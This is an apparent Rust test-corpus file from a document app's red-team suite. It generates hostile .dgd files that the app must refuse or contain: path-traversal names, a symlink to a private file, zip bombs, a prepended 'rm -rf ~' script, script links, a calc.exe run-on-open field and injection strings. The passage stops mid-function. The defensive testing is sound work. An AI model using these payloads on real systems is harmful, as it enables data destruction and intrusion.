//! The hostile corpus: every booby-trapped `.dgd` file, built in code.
//!
//! Each case says what it attacks and what must happen when the desktop
//! app's core opens it: refused outright, or opened with the attack kept
//! harmless (checked by the probes the runner then runs).

use std::io::{Cursor, Read};

use dgd_vault::crypto::{KdfParams, MasterKey, Passphrase};
use dgd_vault::{PLAIN_MAGIC, Package, Protection};
use docugrid_ast::Document;
use docugrid_calc::{CalcWorkbook, CellInput};
use serde_json::{Value, json};

use crate::zipcraft::{Archive, Entry};

/// The passphrase protected cases are made with.
pub const PASSPHRASE: &str = "red team passphrase 4417";

/// What must happen to a case.
#[derive(Debug, Clone)]
pub enum Expect {
    /// Opening must fail with a plain error (after unlocking with
    /// [`PASSPHRASE`] when the file asks for one).
    Refused,
    /// The file may be refused; if it opens, every probe must stay safe.
    Contained(Vec<Probe>),
    /// The file must open (it is a valid document carrying hostile
    /// content), and every probe must stay safe.
    Opens(Vec<Probe>),
}

/// A check run on an opened case.
#[derive(Debug, Clone)]
pub enum Probe {
    /// Live preview: no script, outside link or local path in the SVG.
    Preview,
    /// PDF export: no JavaScript or launch action, the canary never in the
    /// text, and this text, when given, printed literally.
    ExportPdf { literal: Option<String> },
    /// Calc overview answers without harm.
    Calc,
    /// Drawing this stored chart gives an SVG without script.
    Chart(String),
    /// This pipeline's linked data stays locked until the user approves it
    /// in the Trust Banner (needs the data worker).
    DataLocked(String),
    /// After approving everything, this pipeline's SQL is refused or harmless
    /// (needs the data worker).
    SqlApproved(String),
}

impl Probe {
    /// Whether the probe needs the sandboxed data worker.
    #[must_use]
    pub fn needs_data_worker(&self) -> bool {
        matches!(self, Self::DataLocked(_) | Self::SqlApproved(_))
    }
}

/// One hostile file.
#[derive(Debug, Clone)]
pub struct Case {
    /// Attack family, for the report.
    pub group: &'static str,
    /// Short file-name-safe id.
    pub id: String,
    /// What the file tries.
    pub what: String,
    /// The file.
    pub bytes: Vec<u8>,
    /// What must happen.
    pub expect: Expect,
}

/// Where the runner keeps the canary: a private file the corpus tries to
/// read, include, link to, overwrite or leak.
#[derive(Debug, Clone)]
pub struct Ctx {
    /// Absolute path of the canary file, as text.
    pub canary: String,
    /// Absolute path of a folder hostile files try to write into.
    pub drop_dir: String,
}

impl Ctx {
    fn canary_url(&self) -> String {
        let p = self.canary.replace('\\', "/");
        if p.starts_with('/') {
            format!("file://{p}")
        } else {
            format!("file:///{p}")
        }
    }

    fn drop_file(&self, name: &str) -> String {
        let sep = if self.drop_dir.contains('\\') {
            '\\'
        } else {
            '/'
        };
        format!("{}{sep}{name}", self.drop_dir)
    }
}

// ---------------------------------------------------------------- helpers

fn manifest_value(encrypted: bool, snapshots: bool) -> Value {
    json!({
        "format": "dgd",
        "format_version": 1,
        "schema_version": docugrid_ast::SCHEMA_VERSION,
        "app_version": "redteam",
        "encrypted": encrypted,
        "snapshot_embedded": snapshots,
    })
}

fn manifest() -> Vec<u8> {
    manifest_value(false, false).to_string().into_bytes()
}

fn doc_value(title: &str, blocks: Value) -> Value {
    json!({
        "schema_version": docugrid_ast::SCHEMA_VERSION,
        "title": title,
        "sections": [{"id": "s1", "master_page": "report-body", "title": "Body", "blocks": blocks}],
        "comments": [],
    })
}

fn text(t: &str) -> Value {
    json!({"type": "text", "text": t})
}

fn para(id: &str, inlines: Value) -> Value {
    json!({"id": id, "content": {"type": "paragraph", "inlines": inlines}})
}

fn plain_doc() -> Vec<u8> {
    doc_value("Red team", json!([para("p1", json!([text("Hello")]))]))
        .to_string()
        .into_bytes()
}

/// `DGRD` + this ZIP.
fn plain(archive: &Archive) -> Vec<u8> {
    let mut out = PLAIN_MAGIC.to_vec();
    out.extend_from_slice(&archive.to_bytes());
    out
}

/// A good manifest and document plus `extra` entries.
fn with_parts(document: Vec<u8>, extra: Vec<Entry>) -> Vec<u8> {
    let mut entries = vec![
        Entry::deflated(b"manifest.json", &manifest()),
        Entry::deflated(b"document.json", &document),
    ];
    entries.extend(extra);
    plain(&Archive::of(entries))
}

/// A good file with this document.
fn doc_file(document: Value) -> Vec<u8> {
    with_parts(document.to_string().into_bytes(), Vec::new())
}

/// A good file whose one paragraph holds this hostile text.
fn text_file(t: &str) -> Vec<u8> {
    doc_file(doc_value("Red team", json!([para("p1", json!([text(t)]))])))
}

fn blake3_name(dir: &str, ext: &str, bytes: &[u8]) -> String {
    format!("{dir}/{}.{ext}", blake3::hash(bytes).to_hex())
}

fn data_file(queries: Value) -> Vec<u8> {
    with_parts(
        plain_doc(),
        vec![Entry::deflated(
            b"data_queries.json",
            queries.to_string().as_bytes(),
        )],
    )
}

fn sql_file(sql: &str) -> Vec<u8> {
    data_file(json!({
        "version": 1,
        "sources": [{"id": "v1", "display_name": "Hostile view", "kind": {"type": "sql_view", "sql": sql}}],
        "pipelines": [{"id": "pv1", "input": {"source": "v1"}, "name": "Hostile view"}],
    }))
}

fn linked_file(path: &str) -> Vec<u8> {
    data_file(json!({
        "version": 1,
        "sources": [{"id": "src1", "display_name": "figures.csv", "kind": {"type": "csv", "path": path}}],
        "pipelines": [{"id": "p1", "input": {"source": "src1"}, "name": "Figures"}],
    }))
}

fn chart_file(charts: Value, blocks: Value) -> Vec<u8> {
    with_parts(
        doc_value("Red team", blocks).to_string().into_bytes(),
        vec![Entry::deflated(
            b"charts.json",
            charts.to_string().as_bytes(),
        )],
    )
}

fn model_file(xlsx: &[u8]) -> Vec<u8> {
    with_parts(plain_doc(), vec![Entry::stored(b"model.xlsx", xlsx)])
}

/// A raw deflate stream that expands `pattern` repeated to `total` bytes,
/// built without ever holding the expanded bytes: one fully flushed segment
/// (no back-references across it) repeated, then an empty final block.
/// Returns the stream and the CRC-32 of the expanded bytes.
fn deflate_bomb(pattern: &[u8], segment: usize, repeats: usize) -> (Vec<u8>, u32) {
    let chunk = repeated(pattern, segment);
    let seg = flushed(&chunk, flate2::Compression::best());
    let mut out = Vec::with_capacity(seg.len() * repeats + 2);
    let mut crc = crc32fast::Hasher::new();
    for _ in 0..repeats {
        out.extend_from_slice(&seg);
        crc.update(&chunk);
    }
    // An empty final block with fixed Huffman codes.
    out.extend_from_slice(&[0x03, 0x00]);
    (out, crc.finalize())
}

/// `pattern` repeated to exactly `len` bytes.
fn repeated(pattern: &[u8], len: usize) -> Vec<u8> {
    let mut chunk = Vec::with_capacity(len + pattern.len());
    while chunk.len() < len {
        chunk.extend_from_slice(pattern);
    }
    chunk.truncate(len);
    chunk
}

/// Raw deflate of `bytes` as non-final blocks ending in a full flush, so
/// the segment can be followed by any other segment.
fn flushed(bytes: &[u8], level: flate2::Compression) -> Vec<u8> {
    let mut c = flate2::Compress::new(level, false);
    let mut v = Vec::with_capacity(bytes.len() + 1024);
    // The buffer is larger than any deflate output of `bytes`, so one call
    // takes all the input.
    let _ = c.compress_vec(bytes, &mut v, flate2::FlushCompress::Full);
    v
}

/// `data` with every `from` replaced by `to`.
fn replace_all(data: &[u8], from: &[u8], to: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(data.len());
    let mut i = 0;
    while i < data.len() {
        if data[i..].starts_with(from) {
            out.extend_from_slice(to);
            i += from.len();
        } else {
            out.push(data[i]);
            i += 1;
        }
    }
    out
}

/// A small, valid workbook made by DocuGrid's own Calc engine, as ZIP
/// entries (name, data).
fn workbook_entries(cells: &[(i32, i32, CellInput)]) -> Vec<(String, Vec<u8>)> {
    let mut book = CalcWorkbook::new();
    for (row, col, input) in cells {
        // A cell the engine refuses simply stays empty.
        let _ = book.set_cell("Sheet1", *row, *col, input.clone());
    }
    let Ok(xlsx) = book.to_xlsx() else {
        return Vec::new();
    };
    let Ok(mut zip) = zip::ZipArchive::new(Cursor::new(xlsx)) else {
        return Vec::new();
    };
    let mut out = Vec::new();
    for i in 0..zip.len() {
        if let Ok(mut f) = zip.by_index(i) {
            let Ok(name) = f.name().map(|n| n.to_string()) else {
                continue;
            };
            let mut data = Vec::new();
            if f.read_to_end(&mut data).is_ok() {
                out.push((name, data));
            }
        }
    }
    out
}

/// A workbook whose `replace` part is a deflate bomb of `pattern`
/// (`segment` × `repeats` bytes, wrapped in `head` and `tail`).
fn xlsx_bomb(replace: &str, head: &[u8], pattern: &[u8], tail: &[u8], repeats: usize) -> Vec<u8> {
    let parts = workbook_entries(&[(1, 1, CellInput::Number(1.0))]);
    let mut entries: Vec<Entry> = parts
        .iter()
        .filter(|(n, _)| n != replace)
        .map(|(n, d)| Entry::deflated(n.as_bytes(), d))
        .collect();
    // Whole copies of the pattern only, so the expanded part stays
    // well-formed and the parser really has to read all of it.
    let segment = 4 * 1024 * 1024 / pattern.len() * pattern.len();
    let chunk = repeated(pattern, segment);
    let body = flushed(&chunk, flate2::Compression::best());
    let mut stream = flushed(head, flate2::Compression::fast());
    let mut crc = crc32fast::Hasher::new();
    crc.update(head);
    for _ in 0..repeats {
        stream.extend_from_slice(&body);
        crc.update(&chunk);
    }
    stream.extend(flushed(tail, flate2::Compression::fast()));
    crc.update(tail);
    stream.extend_from_slice(&[0x03, 0x00]);
    let size = head.len() + segment * repeats + tail.len();
    let mut bomb = Entry::deflated(replace.as_bytes(), b"");
    bomb.stored = stream;
    bomb.crc = crc.finalize();
    bomb.size = u32::try_from(size).unwrap_or(u32::MAX);
    entries.push(bomb);
    Archive::of(entries).to_bytes()
}

fn encrypted_doc(m_cost_kib: u32, payload: Option<Vec<u8>>) -> Vec<u8> {
    let Ok(pass) = Passphrase::new(PASSPHRASE) else {
        return Vec::new();
    };
    let params = KdfParams {
        m_cost_kib,
        t_cost: 3,
        p_cost: 1,
    };
    let Ok(master) = MasterKey::create(&pass, None, params) else {
        return Vec::new();
    };
    let Ok(document) = Document::new("Protected") else {
        return Vec::new();
    };
    let mut pkg = Package::new(document);
    if let Some(bytes) = payload {
        let _ = pkg.set_part("bibliography.bib", bytes);
    }
    pkg.to_bytes(Protection::Encrypted(&master))
        .unwrap_or_default()
}

fn draft_doc() -> Vec<u8> {
    let Ok(pass) = Passphrase::new(PASSPHRASE) else {
        return Vec::new();
    };
    let params = KdfParams {
        m_cost_kib: 64 * 1024,
        t_cost: 3,
        p_cost: 1,
    };
    let Ok(master) = MasterKey::create(&pass, None, params) else {
        return Vec::new();
    };
    let Ok(document) = Document::new("Draft") else {
        return Vec::new();
    };
    Package::new(document)
        .to_recovery_bytes(Protection::Encrypted(&master))
        .unwrap_or_default()
}

fn png_header(width: u32, height: u32) -> Vec<u8> {
    fn chunk(out: &mut Vec<u8>, kind: &[u8; 4], data: &[u8]) {
        out.extend_from_slice(&u32::try_from(data.len()).unwrap_or(0).to_be_bytes());
        out.extend_from_slice(kind);
        out.extend_from_slice(data);
        let mut h = crc32fast::Hasher::new();
        h.update(kind);
        h.update(data);
        out.extend_from_slice(&h.finalize().to_be_bytes());
    }
    let mut out = b"\x89PNG\r\n\x1a\n".to_vec();
    let mut ihdr = Vec::new();
    ihdr.extend_from_slice(&width.to_be_bytes());
    ihdr.extend_from_slice(&height.to_be_bytes());
    ihdr.extend_from_slice(&[8, 2, 0, 0, 0]); // 8-bit RGB
    chunk(&mut out, b"IHDR", &ihdr);
    // A zlib stream of zeros: a few rows, the rest missing.
    let mut z = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::best());
    let _ = std::io::Write::write_all(&mut z, &vec![0u8; 1024 * 1024]);
    let idat = z.finish().unwrap_or_default();
    chunk(&mut out, b"IDAT", &idat);
    chunk(&mut out, b"IEND", &[]);
    out
}

fn image_file(ext: &str, bytes: &[u8]) -> Vec<u8> {
    let name = blake3_name("assets", ext, bytes);
    let block = json!({"id": "i1", "content": {"type": "image", "asset": name.trim_start_matches("assets/"), "alt": "Picture"}});
    with_parts(
        doc_value("Red team", json!([block]))
            .to_string()
            .into_bytes(),
        vec![Entry::stored(name.as_bytes(), bytes)],
    )
}

// ------------------------------------------------------------------ cases

fn case(group: &'static str, id: &str, what: &str, bytes: Vec<u8>, expect: Expect) -> Case {
    Case {
        group,
        id: id.to_owned(),
        what: what.to_owned(),
        bytes,
        expect,
    }
}

fn refused(group: &'static str, id: &str, what: &str, bytes: Vec<u8>) -> Case {
    case(group, id, what, bytes, Expect::Refused)
}

/// Rendering probes for a file that must open.
fn rendered(literal: Option<&str>) -> Vec<Probe> {
    vec![
        Probe::Preview,
        Probe::ExportPdf {
            literal: literal.map(str::to_owned),
        },
    ]
}

/// The whole corpus.
#[must_use]
pub fn corpus(ctx: &Ctx) -> Vec<Case> {
    let mut v = Vec::new();
    not_dgd(&mut v);
    escapes(&mut v, ctx);
    zip_tricks(&mut v);
    several_documents(&mut v);
    bombs(&mut v);
    bad_parts(&mut v);
    assets(&mut v, ctx);
    hostile_text(&mut v, ctx);
    calc(&mut v, ctx);
    charts(&mut v);
    linked_data(&mut v, ctx);
    sql(&mut v, ctx);
    encrypted(&mut v);
    v
}

fn not_dgd(v: &mut Vec<Case>) {
    const G: &str = "Not a DocuGrid file";
    v.push(refused(G, "empty", "An empty file", Vec::new()));
    let mut noise = Vec::with_capacity(4096);
    let mut x: u32 = 0x1234_5678;
    for _ in 0..4096 {
        x ^= x << 13;
        x ^= x >> 17;
        x ^= x << 5;
        noise.push(x.to_le_bytes()[0]);
    }
    v.push(refused(G, "noise", "Random bytes", noise));
    v.push(refused(
        G,
        "bare-zip",
        "A plain ZIP with no DocuGrid header",
        Archive::of(vec![Entry::deflated(b"document.json", &plain_doc())]).to_bytes(),
    ));
    let mut exe = b"MZ\x90\x00\x03\x00\x00\x00".to_vec();
    exe.extend_from_slice(&[0u8; 120]);
    exe.extend_from_slice(b"PE\0\0This program cannot be run in DOS mode.");
    v.push(refused(
        G,
        "windows-program",
        "A Windows program renamed to .dgd",
        exe,
    ));
    let mut garbage = PLAIN_MAGIC.to_vec();
    garbage.extend_from_slice(b"this is not a zip at all");
    v.push(refused(
        G,
        "header-then-garbage",
        "The DocuGrid header followed by junk",
        garbage,
    ));
    v.push(refused(
        G,
        "protected-header-only",
        "A protected-file header cut short",
        b"DGPQ\x00\x01\x00\x00short".to_vec(),
    ));
    v.push(refused(
        G,
        "recovery-draft",
        "A protected auto-recovery draft passed off as a document",
        draft_doc(),
    ));
}

fn escapes(v: &mut Vec<Case>, ctx: &Ctx) {
    const G: &str = "Escaping the package";
    let names: [(&str, &[u8]); 12] = [
        ("dotdot", b"../../evil.txt"),
        ("dotdot-backslash", b"..\\..\\evil.txt"),
        ("absolute-unix", b"/etc/passwd"),
        ("absolute-windows", b"C:\\Windows\\System32\\evil.dll"),
        ("unc", b"\\\\server\\share\\evil.txt"),
        ("asset-dotdot", b"assets/../../evil.png"),
        ("program", b"evil.exe"),
        (
            "startup-folder",
            b"AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/evil.bat",
        ),
        ("alternate-stream", b"document.json:Zone.Identifier"),
        ("device-name", b"CON"),
        ("nul-in-name", b"theme.json\0.exe"),
        ("canary-path", b"CANARY"),
    ];
    for (id, name) in names {
        let name = if name == b"CANARY" {
            ctx.canary.as_bytes().to_vec()
        } else {
            name.to_vec()
        };
        v.push(refused(
            G,
            &format!("entry-{id}"),
            &format!(
                "A part named {:?} that tries to land outside the package",
                String::from_utf8_lossy(&name)
            ),
            with_parts(plain_doc(), vec![Entry::deflated(&name, b"pwned")]),
        ));
    }
    let mut link = Entry::stored(b"theme.json", ctx.canary.as_bytes());
    link.made_by_os = 3; // Unix
    link.external = 0o120_777 << 16;
    v.push(refused(
        G,
        "symlink",
        "theme.json stored as a symbolic link to a private file",
        with_parts(plain_doc(), vec![link]),
    ));
    let mut dir = Entry::stored(b"assets/", b"");
    dir.external = 0x10;
    v.push(refused(
        G,
        "directory-entry",
        "A folder entry inside the package",
        with_parts(plain_doc(), vec![dir]),
    ));
}

fn zip_tricks(v: &mut Vec<Case>) {
    const G: &str = "ZIP tricks";
    v.push(refused(
        G,
        "duplicate-document",
        "Two document.json parts (the second one hidden from some readers)",
        with_parts(
            plain_doc(),
            vec![Entry::deflated(
                b"document.json",
                doc_value("Other", json!([])).to_string().as_bytes(),
            )],
        ),
    ));
    let mut a = Archive::of(vec![
        Entry::deflated(b"manifest.json", &manifest()),
        Entry::deflated(b"document.json", &plain_doc()),
        Entry::deflated(b"theme.json", b"{}"),
    ]);
    a.overlap = true;
    v.push(refused(
        G,
        "overlapping-entries",
        "Every entry pointing at the same bytes",
        plain(&a),
    ));
    let mut bad_crc = Entry::deflated(b"document.json", &plain_doc());
    bad_crc.crc ^= 0xDEAD_BEEF;
    v.push(refused(
        G,
        "bad-checksum",
        "document.json with a wrong checksum",
        plain(&Archive::of(vec![
            Entry::deflated(b"manifest.json", &manifest()),
            bad_crc,
        ])),
    ));
    let mut short = Entry::deflated(b"document.json", &plain_doc());
    short.size /= 2;
    v.push(refused(
        G,
        "size-lie",
        "document.json longer than its declared size",
        plain(&Archive::of(vec![
            Entry::deflated(b"manifest.json", &manifest()),
            short,
        ])),
    ));
    let mut enc = Entry::deflated(b"document.json", &plain_doc());
    enc.flags |= 1;
    v.push(refused(
        G,
        "zip-encrypted-entry",
        "document.json flagged as ZIP-encrypted",
        plain(&Archive::of(vec![
            Entry::deflated(b"manifest.json", &manifest()),
            enc,
        ])),
    ));
    let mut z64 = Archive::of(vec![
        Entry::deflated(b"manifest.json", &manifest()),
        Entry::deflated(b"document.json", &plain_doc()),
    ]);
    z64.zip64_marker = true;
    v.push(refused(G, "zip64", "A ZIP64 end record", plain(&z64)));
    let mut comment = Archive::of(vec![
        Entry::deflated(b"manifest.json", &manifest()),
        Entry::deflated(b"document.json", &plain_doc()),
    ]);
    comment.comment = b"<script>alert(1)</script>".to_vec();
    v.push(refused(
        G,
        "archive-comment",
        "Script hidden in the archive comment",
        plain(&comment),
    ));
    let mut prefix = Archive::of(vec![
        Entry::deflated(b"manifest.json", &manifest()),
        Entry::deflated(b"document.json", &plain_doc()),
    ]);
    prefix.prefix = b"#!/bin/sh\nrm -rf ~\n".to_vec();
    v.push(refused(
        G,
        "prepended-script",
        "A shell script glued in front of the ZIP",
        plain(&prefix),
    ));
    let mut many = vec![
        Entry::stored(b"manifest.json", &manifest()),
        Entry::stored(b"document.json", &plain_doc()),
    ];
    for i in 0..10_050u32 {
        many.push(Entry::stored(
            format!("snapshots/t{i}.parquet").as_bytes(),
            b"PAR1xxxxPAR1",
        ));
    }
    v.push(refused(
        G,
        "too-many-entries",
        "More than 10,000 parts",
        plain(&Archive::of(many)),
    ));
    let mut odd = Entry::stored(b"document.json", &plain_doc());
    odd.method = 12; // bzip2
    v.push(refused(
        G,
        "odd-compression",
        "document.json in a compression method the app does not use",
        plain(&Archive::of(vec![
            Entry::deflated(b"manifest.json", &manifest()),
            odd,
        ])),
    ));
}

/// A file with this list of documents (Phase MD) and these documents.
fn listed_file(list: &Value, documents: &[(&str, Vec<u8>)], extra: Vec<Entry>) -> Vec<u8> {
    let mut m = manifest_value(false, false);
    m["format_version"] = json!(2);
    let mut entries = vec![
        Entry::deflated(b"manifest.json", m.to_string().as_bytes()),
        Entry::deflated(b"documents.json", list.to_string().as_bytes()),
    ];
    for (id, document) in documents {
        let name = format!("documents/{id}.json");
        entries.push(Entry::deflated(name.as_bytes(), document));
    }
    entries.extend(extra);
    plain(&Archive::of(entries))
}

/// A list with these documents in one group.
fn list_of(open: &str, ids: &[&str]) -> Value {
    let documents: Vec<Value> = ids.iter().map(|id| json!({ "id": id })).collect();
    json!({"open": open, "groups": [{"name": "Reports", "documents": documents}]})
}

/// A document that shows its setting `name`.
fn with_setting(name: &str, value: &str) -> Vec<u8> {
    let pill = json!({"type": "data_pill", "reference": format!("Settings[{name}]")});
    let mut doc = doc_value("Settings", json!([para("p1", json!([pill]))]));
    doc["settings"] = json!([{"name": name, "value": {"type": "text", "value": value}}]);
    doc.to_string().into_bytes()
}

/// A document with these changes to the file's look.
fn with_look(look: &Value) -> Vec<u8> {
    let mut doc = doc_value("Look", json!([para("p1", json!([text("x")]))]));
    doc["look"] = look.clone();
    with_parts(doc.to_string().into_bytes(), Vec::new())
}

fn several_documents(v: &mut Vec<Case>) {
    const G: &str = "Several documents";
    let two = list_of("a", &["a", "b"]);
    let both = [("a", plain_doc()), ("b", plain_doc())];
    let link = json!([para(
        "p1",
        json!([{
            "type": "text", "text": "x", "marks": {"link": "javascript:alert(1)"}
        }])
    )]);
    let hostile = doc_value("Other", link).to_string().into_bytes();
    let many: Vec<String> = (0..201).map(|n| format!("d{n}")).collect();
    let many: Vec<&str> = many.iter().map(String::as_str).collect();
    let mut named = two.clone();
    named["groups"][0]["documents"][1]["name"] = json!("x\u{202e}\n<script>");
    let rows = json!({"b": {"settings": [], "views": {"v": {"columns": ["A"], "types": [], "rows": [[1, 2]]}}}});
    let mut run = two.clone();
    run["run_on_open"] = json!("calc.exe");
    let cases = [
        (
            "documents-both-layouts",
            "A list of documents and a document.json that nothing shows",
            listed_file(
                &two,
                &both,
                vec![Entry::deflated(b"document.json", &plain_doc())],
            ),
        ),
        (
            "documents-unlisted",
            "A document that is not on the list, carried along unseen",
            listed_file(&list_of("a", &["a"]), &both, Vec::new()),
        ),
        (
            "documents-missing",
            "A list naming a document that is not there",
            listed_file(&two, &both[..1], Vec::new()),
        ),
        (
            "documents-twice",
            "A list naming one document twice",
            listed_file(&list_of("a", &["a", "b", "b"]), &both, Vec::new()),
        ),
        (
            "documents-open-unknown",
            "A list whose open document is not on it",
            listed_file(&list_of("c", &["a", "b"]), &both, Vec::new()),
        ),
        (
            "documents-path-id",
            "A document id that is a path",
            listed_file(&list_of("a", &["a", "../../b"]), &both, Vec::new()),
        ),
        (
            "documents-too-many",
            "A list of more documents than a file may hold",
            listed_file(&list_of("d0", &many), &[], Vec::new()),
        ),
        (
            "documents-hostile-name",
            "A document name with a line break, markup and a direction mark",
            listed_file(&named, &both, Vec::new()),
        ),
        (
            "documents-list-unknown-field",
            "A list of documents with an extra field",
            listed_file(&run, &both, Vec::new()),
        ),
        (
            "documents-hostile-behind",
            "A script link in a document that is not the open one",
            listed_file(&two, &[("a", plain_doc()), ("b", hostile)], Vec::new()),
        ),
        (
            "settings-ragged-rows",
            "Kept rows of a document that are not a table",
            listed_file(
                &two,
                &both,
                vec![Entry::deflated(
                    b"setting_rows.json",
                    rows.to_string().as_bytes(),
                )],
            ),
        ),
        (
            "documents-hostile-sql-history",
            "A SQL history that carries more than statements",
            with_parts(
                plain_doc(),
                vec![Entry::deflated(
                    b"sql_history.json",
                    br#"{"entries": [{"at": "2026-12-28T03:00:00Z", "sql": "select 1", "run_on_open": true}]}"#,
                )],
            ),
        ),
        (
            "settings-hostile-name",
            "A document setting whose name would end the reference to it",
            with_parts(with_setting("A]+Sheet1!B[2", "x"), Vec::new()),
        ),
        (
            "look-hostile-font",
            "A document's own font whose name would end the markup around it",
            with_look(&json!({"type": {"font": "x\"); #read(\"C:/secret"}})),
        ),
        (
            "look-style-link",
            "A document's change to a style that brings a script link",
            with_look(&json!({"styles": {"key": {"text": {"link": "javascript:alert(1)"}}}})),
        ),
        (
            "look-huge-size",
            "A document's own heading of a million points",
            with_look(&json!({"type": {"heading_size_pt": [1e6, null, null, null, null, null]}})),
        ),
        (
            "documents-old-manifest",
            "A list of documents in a file that says it has one document",
            with_parts(
                plain_doc(),
                vec![
                    Entry::deflated(b"documents.json", two.to_string().as_bytes()),
                    Entry::deflated(b"documents/a.json", &plain_doc()),
                    Entry::deflated(b"documents/b.json", &plain_doc()),
                ],
            ),
        ),
    ];
    for (id, what, bytes) in cases {
        v.push(refused(G, id, what, bytes));
    }
    let markup = "<script>alert(1)</script>";
    let formula = "\"&HYPERLINK(\"https://example.com\")&\"";
    v.push(case(
        G,
        "settings-formula-text",
        "A document setting with the text of a formula, shown as text",
        with_parts(with_setting("Period", formula), Vec::new()),
        Expect::Opens(rendered(Some(formula))),
    ));
    let shown = doc_value("Shown", json!([para("p1", json!([text(markup)]))]));
    v.push(case(
        G,
        "documents-good",
        "Two documents, the open one with markup as its text",
        listed_file(
            &list_of("b", &["a", "b"]),
            &[("a", plain_doc()), ("b", shown.to_string().into_bytes())],
            Vec::new(),
        ),
        Expect::Opens(rendered(Some(markup))),
    ));
}

fn bombs(v: &mut Vec<Case>) {
    const G: &str = "Zip bombs";
    // 64 MiB of spaces inside theme.json: about 1000:1.
    let (stream, crc) = deflate_bomb(b"                ", 4 * 1024 * 1024, 16);
    let mut theme = Entry::deflated(b"theme.json", b"");
    theme.stored = stream;
    theme.crc = crc;
    theme.size = 64 * 1024 * 1024;
    v.push(refused(
        G,
        "ratio-bomb",
        "theme.json that expands about 1000 times (64 MiB)",
        with_parts(plain_doc(), vec![theme]),
    ));
    let mut huge = Entry::deflated(b"bibliography.bib", b"@misc{x}");
    huge.size = u32::MAX - 1;
    v.push(refused(
        G,
        "declared-4gib",
        "bibliography.bib claiming to be 4 GiB",
        with_parts(plain_doc(), vec![huge]),
    ));
    // The bomb that the package check can't see: a stored model.xlsx whose
    // own ZIP holds a 1 GiB shared-strings part.
    v.push(case(
        G,
        "workbook-bomb",
        "A spreadsheet inside the file whose shared strings expand to 1 GiB",
        model_file(&xlsx_bomb(
            "xl/sharedStrings.xml",
            br#"<?xml version="1.0" encoding="UTF-8"?><sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">"#,
            b"<si><t>a</t></si>",
            b"</sst>",
            256,
        )),
        Expect::Refused,
    ));
    v.push(case(
        G,
        "workbook-styles-bomb",
        "A spreadsheet inside the file whose styles part expands to 512 MiB",
        model_file(&xlsx_bomb(
            "xl/styles.xml",
            br#"<?xml version="1.0" encoding="UTF-8"?><styleSheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><fonts>"#,
            b"<font><sz val=\"11\"/></font>",
            b"</fonts></styleSheet>",
            128,
        )),
        Expect::Refused,
    ));
}

fn bad_parts(v: &mut Vec<Case>) {
    const G: &str = "Broken or lying parts";
    v.push(refused(
        G,
        "no-manifest",
        "No manifest.json",
        plain(&Archive::of(vec![Entry::deflated(
            b"document.json",
            &plain_doc(),
        )])),
    ));
    v.push(refused(
        G,
        "no-document",
        "No document.json",
        plain(&Archive::of(vec![Entry::deflated(
            b"manifest.json",
            &manifest(),
        )])),
    ));
    let manifests: [(&str, &str, Value); 6] = [
        ("wrong-format", "A manifest for another format", {
            let mut m = manifest_value(false, false);
            m["format"] = json!("docx");
            m
        }),
        (
            "future-version",
            "A manifest from a future format version",
            {
                let mut m = manifest_value(false, false);
                m["format_version"] = json!(99);
                m
            },
        ),
        ("future-schema", "A document schema from the future", {
            let mut m = manifest_value(false, false);
            m["schema_version"] = json!(999);
            m
        }),
        ("unknown-field", "A manifest with an extra field", {
            let mut m = manifest_value(false, false);
            m["run_on_open"] = json!("calc.exe");
            m
        }),
        (
            "claims-encrypted",
            "A plain file whose manifest says it was encrypted",
            manifest_value(true, false),
        ),
        ("bad-app-version", "An app version with markup in it", {
            let mut m = manifest_value(false, false);
            m["app_version"] = json!("<img src=x onerror=alert(1)>");
            m
        }),
    ];
    for (id, what, m) in manifests {
        v.push(refused(
            G,
            id,
            what,
            plain(&Archive::of(vec![
                Entry::deflated(b"manifest.json", m.to_string().as_bytes()),
                Entry::deflated(b"document.json", &plain_doc()),
            ])),
        ));
    }
    v.push(refused(
        G,
        "invalid-json",
        "document.json that is not JSON",
        with_parts(b"{\"schema_version\": 1, \"title\": ".to_vec(), Vec::new()),
    ));
    let deep = format!("{}{}", "[".repeat(200_000), "]".repeat(200_000));
    v.push(refused(
        G,
        "deep-nesting",
        "document.json nested 200,000 levels deep",
        with_parts(deep.into_bytes(), Vec::new()),
    ));
    let mut d = doc_value("Red team", json!([para("p1", json!([text("x")]))]));
    d["run_macro"] = json!("Auto_Open");
    v.push(refused(
        G,
        "document-unknown-field",
        "document.json with an extra field",
        doc_file(d),
    ));
    v.push(refused(
        G,
        "heading-level-9",
        "A heading level the app has no style for",
        doc_file(doc_value(
            "Red team",
            json!([{"id": "h1", "content": {"type": "heading", "level": 9, "inlines": [text("x")]}}]),
        )),
    ));
    v.push(refused(
        G,
        "bad-block-id",
        "A block id with markup and path characters",
        doc_file(doc_value(
            "Red team",
            json!([para("../<script>", json!([text("x")]))]),
        )),
    ));
    v.push(case(
        G,
        "theme-junk",
        "theme.json with font paths and junk colours",
        with_parts(
            plain_doc(),
            vec![Entry::deflated(
                b"theme.json",
                br#"{"fonts":{"body":"../../../../Windows/Fonts/evil.ttf"},"colors":{"accent":"url(javascript:alert(1))"}}"#,
            )],
        ),
        Expect::Contained(rendered(None)),
    ));
    v.push(refused(
        G,
        "bibliography-nul",
        "A bibliography with NUL characters",
        with_parts(
            plain_doc(),
            vec![Entry::deflated(
                b"bibliography.bib",
                b"@misc{a,\0title={x}}",
            )],
        ),
    ));
    v.push(refused(
        G,
        "fake-snapshot",
        "A data snapshot that is not Parquet",
        with_parts(
            plain_doc(),
            vec![Entry::stored(b"snapshots/t1.parquet", b"MZ not parquet")],
        ),
    ));
}

fn assets(v: &mut Vec<Case>, ctx: &Ctx) {
    const G: &str = "Pictures and fonts";
    let png = png_header(1, 1);
    let wrong = blake3_name("assets", "png", b"something else");
    v.push(refused(
        G,
        "hash-mismatch",
        "A picture whose content does not match its name",
        with_parts(plain_doc(), vec![Entry::stored(wrong.as_bytes(), &png)]),
    ));
    let exe = b"MZ\x90\x00 pretend program".to_vec();
    let disguised = blake3_name("assets", "png", &exe);
    v.push(refused(
        G,
        "program-as-png",
        "A Windows program named as a PNG picture",
        with_parts(plain_doc(), vec![Entry::stored(disguised.as_bytes(), &exe)]),
    ));
    v.push(refused(
        G,
        "missing-picture",
        "A picture block whose picture is not in the file",
        doc_file(doc_value(
            "Red team",
            json!([{"id": "i1", "content": {"type": "image", "asset": format!("{}.png", "a".repeat(64)), "alt": "x"}}]),
